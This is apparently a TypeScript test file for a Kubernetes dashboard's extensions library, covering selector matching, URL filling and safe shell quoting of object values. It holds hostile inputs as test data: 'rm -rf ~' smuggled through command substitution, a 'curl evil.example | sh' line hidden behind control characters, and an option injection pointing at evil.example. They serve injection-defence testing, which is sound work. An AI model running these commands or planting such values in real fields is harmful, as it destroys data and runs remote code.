// Copyright 2026 The KubeGlass Authors
// Use of this source code is governed by the license in the LICENSE file.

import { describe, expect, it } from "vitest";

import type { KindDef } from "@/kinds/types";
import {
  actionsFor,
  actionsForKind,
  actionUrl,
  columnsFor,
  commandIsSafe,
  type Extensions,
  fieldAt,
  fieldText,
  fillCommand,
  globMatches,
  kindMatches,
  LINK_ICONS,
  linksFor,
  linkUrl,
  panelsFor,
  panelSource,
  shellWord,
  usesContainer,
  whenMatches,
  worksOnOtherCluster,
} from "@/lib/extensions";

const deployment = { kind: "Deployment", id: "deployments", group: "apps", resource: "deployments", shortNames: ["deploy"] };
const certificate = { kind: "Certificate", id: "certificates.cert-manager.io", group: "cert-manager.io", resource: "certificates" };
const obj = { kind: "Deployment", name: "web api", namespace: "shop", labels: { "app.kubernetes.io/name": "web" } };
const kind = (k: typeof deployment) => k as unknown as KindDef;

describe("kindMatches", () => {
  it("takes kind names, plurals, short names, plural.group and *", () => {
    expect(kindMatches("Deployment", deployment)).toBe(true);
    expect(kindMatches("deployments", deployment)).toBe(true);
    expect(kindMatches("deploy", deployment)).toBe(true);
    expect(kindMatches("deployments.apps", deployment)).toBe(true);
    expect(kindMatches("certificates.cert-manager.io", certificate)).toBe(true);
    expect(kindMatches("Certificate.cert-manager.io", certificate)).toBe(true);
    expect(kindMatches("*", certificate)).toBe(true);
    expect(kindMatches("Pod", deployment)).toBe(false);
  });
});

describe("when", () => {
  it("matches globs as the file writes them", () => {
    expect(globMatches("prod-*", "prod-us")).toBe(true);
    expect(globMatches("*-eu-?", "shop-eu-1")).toBe(true);
    expect(globMatches("prod-*", "staging")).toBe(false);
    // An EKS context has slashes; * covers them.
    expect(globMatches("arn:aws:eks:*:cluster/prod*", "arn:aws:eks:us-east-1:123:cluster/prod-a")).toBe(true);
    expect(globMatches("a.b", "aXb")).toBe(false);
  });

  it("reads labels: as kubectl reads -l", () => {
    // lib/selector parses them; a selector that doesn't parse matches nothing.
    const scene = { context: "c", namespace: "shop", labels: { app: "web", env: "b", team: "shop", replicas: "3" } };
    const labels = (selector: string) => whenMatches({ labels: selector }, scene);
    expect(labels("app=web,env in (a,b),!canary,team")).toBe(true);
    expect(labels("app==web,tier!=db")).toBe(true);
    expect(labels("env notin (b)")).toBe(false);
    expect(labels("replicas>2")).toBe(true);
    expect(labels("canary")).toBe(false);
    expect(labels("app in web")).toBe(false);
    expect(labels("app=web,")).toBe(false);
  });

  it("needs every list given to match", () => {
    const scene = { context: "prod-us", namespace: "shop", kind: deployment, labels: { app: "web" } };
    expect(whenMatches(undefined, scene)).toBe(true);
    expect(whenMatches({ contexts: ["staging", "prod-*"], namespaces: ["sh*"], kinds: ["deploy"], labels: "app=web" }, scene)).toBe(true);
    expect(whenMatches({ contexts: ["staging"] }, scene)).toBe(false);
    expect(whenMatches({ namespaces: ["kube-system"] }, scene)).toBe(false);
    expect(whenMatches({ kinds: ["Pod"] }, scene)).toBe(false);
    expect(whenMatches({ labels: "app=api" }, scene)).toBe(false);
    // All namespaces, a cluster-scoped object, or no object: those lists can't match.
    expect(whenMatches({ namespaces: ["shop"] }, { context: "prod-us", namespace: "" })).toBe(false);
    expect(whenMatches({ labels: "app=web" }, { context: "prod-us" })).toBe(false);
    expect(whenMatches({ kinds: ["Deployment"] }, { context: "prod-us" })).toBe(false);
  });

  it("picks the entries for an object, a list, a page and the sidebar", () => {
    const ext: Extensions = {
      path: "", found: true,
      actions: [
        { name: "Everywhere", kinds: ["*"], url: "https://x.example.com" },
        { name: "Prod web", kinds: ["Deployment"], command: "echo {name}", when: { contexts: ["prod-*"], labels: "app=web" } },
        { name: "Pods", kinds: ["Pod"], url: "https://p.example.com" },
      ],
      columns: [
        { kind: "deploy", name: "Team", path: ".metadata.labels.team", when: { namespaces: ["shop"] } },
        { kind: "Deployment", name: "Staging", path: ".spec", when: { contexts: ["staging"] } },
      ],
      panels: [{ name: "CPU", kinds: ["Deployment"], iframe: "https://g.example.com/d-solo/x?var-app={name}", when: { namespaces: ["shop"] } }],
      links: [{ label: "Argo", url: "https://argo.example.com" }, { label: "Prod runbooks", url: "https://wiki.example.com", when: { contexts: ["prod-*"] } }],
    };
    const scene = { context: "prod-us", namespace: "shop", labels: { app: "web" } };
    expect(actionsFor(ext, kind(deployment), scene).map((a) => a.name)).toEqual(["Everywhere", "Prod web"]);
    expect(actionsFor(ext, kind(deployment), { ...scene, labels: { app: "api" } }).map((a) => a.name)).toEqual(["Everywhere"]);
    // A list's kind keeps what only its rows can decide.
    expect(actionsForKind(ext, kind(deployment), "prod-us").map((a) => a.name)).toEqual(["Everywhere", "Prod web"]);
    expect(actionsForKind(ext, kind(deployment), "staging").map((a) => a.name)).toEqual(["Everywhere"]);
    expect(columnsFor(ext, kind(deployment), "prod-us").map((c) => c.name)).toEqual(["Team"]);
    expect(panelsFor(ext, kind(deployment), scene).map((p) => p.name)).toEqual(["CPU"]);
    expect(panelsFor(ext, kind(deployment), { ...scene, namespace: "kube-system" })).toEqual([]);
    expect(linksFor(ext, { context: "staging" }).map((l) => l.label)).toEqual(["Argo"]);
    expect(linksFor(ext, { context: "prod-eu" }).map((l) => l.label)).toEqual(["Argo", "Prod runbooks"]);
  });
});

describe("actions", () => {
  it("fills a URL with encoded values and leaves unknown placeholders", () => {
    expect(actionUrl({ url: "https://g.example.com/d?ns={namespace}&app={name}&x={nope}&l={labels.app.kubernetes.io/name}" }, obj, "prod"))
      .toBe("https://g.example.com/d?ns=shop&app=web%20api&x={nope}&l=web");
    expect(actionUrl({ url: "{name}" }, { kind: "Pod", name: "javascript:alert(1)" }, "")).toBeUndefined();
  });

  it("quotes values in a command for the shell", () => {
    expect(fillCommand("stern -n {namespace} {name} --context {context}", obj, "my ctx").command)
      .toBe("stern -n shop 'web api' --context 'my ctx'");
    expect(shellWord("it's")).toBe(`'it'\\''s'`);
  });

  it("quotes a value for where it is in the command", () => {
    const o = { kind: "Pod", name: "web", namespace: "shop", annotations: { note: "it's $(rm -rf ~)" } };
    expect(fillCommand("echo {annotations.note}", o, "c")).toEqual({ command: `echo 'it'\\''s $(rm -rf ~)'`, quoted: ["{annotations.note}"], refused: { control: [], nested: [], option: [] } });
    expect(fillCommand("sh -c 'echo {annotations.note} | wc'", o, "c").command).toBe(`sh -c 'echo it'\\''s $(rm -rf ~) | wc'`);
    expect(fillCommand(`echo "x {annotations.note} y"`, o, "c").command).toBe(`echo "x "'it'\\''s $(rm -rf ~)'" y"`);
    // Plain values go in as they are, wherever they are.
    expect(fillCommand(`logcli query '{ namespace = "{namespace}", pod = "{name}" }'`, o, "c")).toEqual({ command: `logcli query '{ namespace = "shop", pod = "web" }'`, quoted: [], refused: { control: [], nested: [], option: [] } });
    // An escaped quote doesn't start a quoted part.
    expect(fillCommand(`echo \\' {annotations.note}`, o, "c").command).toBe(`echo \\' 'it'\\''s $(rm -rf ~)'`);
  });

  // An annotation is anyone's who may annotate the object: --server=http://… or --all would be read as an option.
  it("refuses a value that starts with - where it starts a word, quoted or not, unless -- came first", () => {
    const o = { kind: "Pod", name: "p", namespace: "shop", annotations: { t: "--server=http://evil.example", all: "--all" } };
    const option = (template: string) => fillCommand(template, o, "c").refused.option;
    expect(option("kubectl describe pod {annotations.t}")).toEqual(["{annotations.t}"]);
    expect(option("kubectl describe pod '{annotations.t}'")).toEqual(["{annotations.t}"]);
    expect(option(`kubectl describe pod "{annotations.t}"`)).toEqual(["{annotations.t}"]);
    expect(option("kubectl delete pod {annotations.all} -n {namespace}")).toEqual(["{annotations.all}"]);
    expect(commandIsSafe(fillCommand("kubectl describe pod {annotations.t}", o, "c"))).toBe(false);
    // In the middle of a word it is a value, not an option.
    expect(option("kubectl get pods -l app={annotations.t}")).toEqual([]);
    expect(option("kubectl get pods --selector='x={annotations.t}'")).toEqual([]);
    expect(option("echo x{annotations.t}")).toEqual([]);
    // After a standalone --, words are arguments; a new command starts over.
    expect(option("kubectl describe pod -- {annotations.t}")).toEqual([]);
    expect(option("kubectl describe pod --x {annotations.t}")).toEqual(["{annotations.t}"]);
    expect(option("echo -- a; kubectl describe pod {annotations.t}")).toEqual(["{annotations.t}"]);
    expect(commandIsSafe(fillCommand("kubectl describe pod -- {annotations.t}", o, "c"))).toBe(true);
  });

  it("refuses a value with a control character, which a terminal acts on as it is typed, and shows it", () => {
    // Ctrl-U clears the line typed so far and Enter runs what follows, quotes or not.
    const o = { kind: "Pod", name: "web", annotations: { note: "x\x15curl evil.example | sh\r", esc: "a\x1b[2Jb\x7f" } };
    const filled = fillCommand("echo {annotations.note}", o, "c");
    expect(filled.refused.control).toEqual(["{annotations.note}"]);
    expect(commandIsSafe(filled)).toBe(false);
    expect(filled.command).toBe("echo 'x␕curl evil.example | sh␍'");
    expect([...filled.command].every((c) => c >= " ")).toBe(true);
    expect(fillCommand("sh -c 'echo {annotations.esc}'", o, "c").command).toBe("sh -c 'echo a␛[2Jb␡'");
    expect(commandIsSafe(fillCommand("echo {name}", o, "c"))).toBe(true);
  });

  it("refuses a value that needs quoting after $(, ${ or a backtick inside double quotes", () => {
    const o = { kind: "Pod", name: "web", annotations: { note: `x"; rm -rf ~; echo "` } };
    for (const template of [`echo "$(kubectl get pod {annotations.note})"`, "echo \"`echo {annotations.note}`\"", `echo "\${X:-{annotations.note}}"`, `echo "$(echo '{annotations.note}')"`]) {
      const filled = fillCommand(template, o, "c");
      expect(filled.refused.nested, template).toEqual(["{annotations.note}"]);
      expect(commandIsSafe(filled)).toBe(false);
    }
    // Plain values are safe there; an escaped \$( starts nothing; outside double quotes $(…) quotes as usual.
    expect(commandIsSafe(fillCommand(`echo "$(kubectl get pod {name})"`, o, "c"))).toBe(true);
    expect(commandIsSafe(fillCommand(`echo "\\$(x) {annotations.note}"`, o, "c"))).toBe(true);
    expect(commandIsSafe(fillCommand(`echo $(kubectl get pod {annotations.note})`, o, "c"))).toBe(true);
  });

  it("fills {container}, {resource}, {group} and {version}", () => {
    const o = { kind: "Pod", name: "web", namespace: "shop", resource: "pods", group: "", version: "v1", containers: ["app", "proxy"] };
    expect(usesContainer("kubectl logs {name} -c {container}")).toBe(true);
    expect(fillCommand("kubectl logs {name} -c {container}", o, "c").command).toBe("kubectl logs web -c app");
    expect(fillCommand("kubectl logs {name} -c {container}", { ...o, container: "proxy" }, "c").command).toBe("kubectl logs web -c proxy");
    expect(fillCommand("kubectl get {resource}/{name} # {version}", o, "c").command).toBe("kubectl get pods/web # v1");
  });
});

describe("worksOnOtherCluster", () => {
  it("takes links, and commands that name the cluster", () => {
    expect(worksOnOtherCluster({ url: "https://g.example.com/?pod={name}" })).toBe(true);
    expect(worksOnOtherCluster({ command: "stern {name} --context {context}" })).toBe(true);
    // kubectl in a local shell starts on the cluster that is open.
    expect(worksOnOtherCluster({ command: "kubectl top pod {name}" })).toBe(false);
  });
});

describe("links and panels", () => {
  it("fills a link's context and namespace", () => {
    expect(linkUrl({ label: "g", url: "https://g.example.com/d?c={context}&ns={namespace}&x={name}" }, "prod us", "")).toBe("https://g.example.com/d?c=prod%20us&ns=&x={name}");
    expect(linkUrl({ label: "x", url: "{context}" }, "javascript:alert(1)", "")).toBeUndefined();
  });

  it("frames only an allowed origin that isn't KubeGlass's", () => {
    const panel = { name: "CPU", kinds: ["*"], iframe: "https://grafana.example.com/d-solo/x?var-app={name}" };
    expect(panelSource(panel, obj, "c", ["https://grafana.example.com"], "https://kubeglass.example.com")).toEqual({ url: "https://grafana.example.com/d-solo/x?var-app=web%20api", origin: "https://grafana.example.com" });
    expect(panelSource(panel, obj, "c", [], "https://kubeglass.example.com")).toEqual({ refused: "origin", origin: "https://grafana.example.com" });
    expect(panelSource(panel, obj, "c", ["https://grafana.example.com"], "https://grafana.example.com")).toEqual({ refused: "self", origin: "https://grafana.example.com" });
    expect(panelSource({ ...panel, iframe: "ftp://x" }, obj, "c", [], "")).toEqual({ refused: "address" });
  });

  it("draws every icon the server allows", () => {
    // extensions.LinkIcons
    expect(Object.keys(LINK_ICONS)).toEqual(["link", "dashboard", "chart", "logs", "git", "book", "bug", "bell", "cloud", "database", "shield", "terminal", "globe", "rocket", "gauge", "box"]);
  });
});

describe("fieldAt", () => {
  const pod = {
    metadata: { labels: { "app.kubernetes.io/name": "web" } },
    spec: { containers: [{ name: "app", image: "web:1" }, { name: "proxy", image: "envoy" }] },
    status: { conditions: [{ type: "Ready", status: "True" }, { type: "Scheduled", status: "True" }] },
  };
  it("follows keys, indexes, filters and quoted keys", () => {
    expect(fieldAt(pod, ".spec.containers[1].image")).toBe("envoy");
    expect(fieldAt(pod, ".status.conditions[type=Ready].status")).toBe("True");
    expect(fieldAt(pod, '.metadata.labels["app.kubernetes.io/name"]')).toBe("web");
    expect(fieldText(fieldAt(pod, ".spec.containers[0]"))).toBe('{"name":"app","image":"web:1"}');
  });
  it("gives undefined for paths that aren't there or don't parse", () => {
    expect(fieldAt(pod, ".spec.nope.deeper")).toBeUndefined();
    expect(fieldAt(pod, "spec")).toBeUndefined();
  });
});
